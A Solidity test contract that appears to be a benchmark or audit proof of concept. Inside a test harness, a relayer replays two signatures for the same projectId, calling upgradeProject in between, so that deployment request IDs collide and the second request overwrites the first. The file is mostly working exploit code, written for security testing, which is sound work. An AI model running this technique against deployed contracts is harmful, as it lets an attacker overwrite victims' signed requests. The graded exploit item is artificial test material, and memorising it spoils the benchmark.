// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L07b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes memory sig1 = _sign(pk, pid, proposal, url1);
        bytes memory sig2 = _sign(pk, pid, proposal, url2);

        vm.startPrank(relayer);
        bytes32 id1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url1, sig1);
        // reset the project's deployment slot so a second request can be made on the same projectId
        blueprint.upgradeProject(pid);
        bytes32 id2 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url2, sig2);
        vm.stopPrank();

        // Harmful outcome: the second relayed request collides with and overwrites the first.
        assertEq(id1, id2, "requestIDs did not collide");
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}

